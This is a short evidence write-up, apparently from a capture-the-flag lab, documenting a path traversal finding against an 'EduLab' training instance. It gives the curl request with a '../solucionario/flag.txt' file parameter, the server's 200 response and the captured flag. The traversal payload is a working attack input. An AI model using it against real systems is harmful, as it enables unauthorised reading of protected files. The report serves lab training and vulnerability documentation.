# TH-012 — Evidence

## Successful request

The following request was executed against the EduLab lab instance using the authenticated student session. The cookie value is intentionally omitted.

```bash
curl -sS -i -b "$COOKIE" -G \
  "$BASE/api/materials/download" \
  --data-urlencode "file=../solucionario/flag.txt"
```

## Server response

The observed response began with:

```http
HTTP/1.1 200 OK
content-disposition: inline; filename="flag.txt"
content-type: text/plain; charset=utf-8
```

The response body returned:

```text
TH{path_tr4versal_solucionario_filtrado}
```

## Evidence assessment

- HTTP status **200 OK** confirms a successful download response.
- The response filename is `flag.txt`.
- The requested relative path traverses out of the public materials directory into the sibling `solucionario/` directory.
- No session cookie or password is stored in this report.
- The finding is limited to the demonstrated file and endpoint; broader filesystem access was not tested.
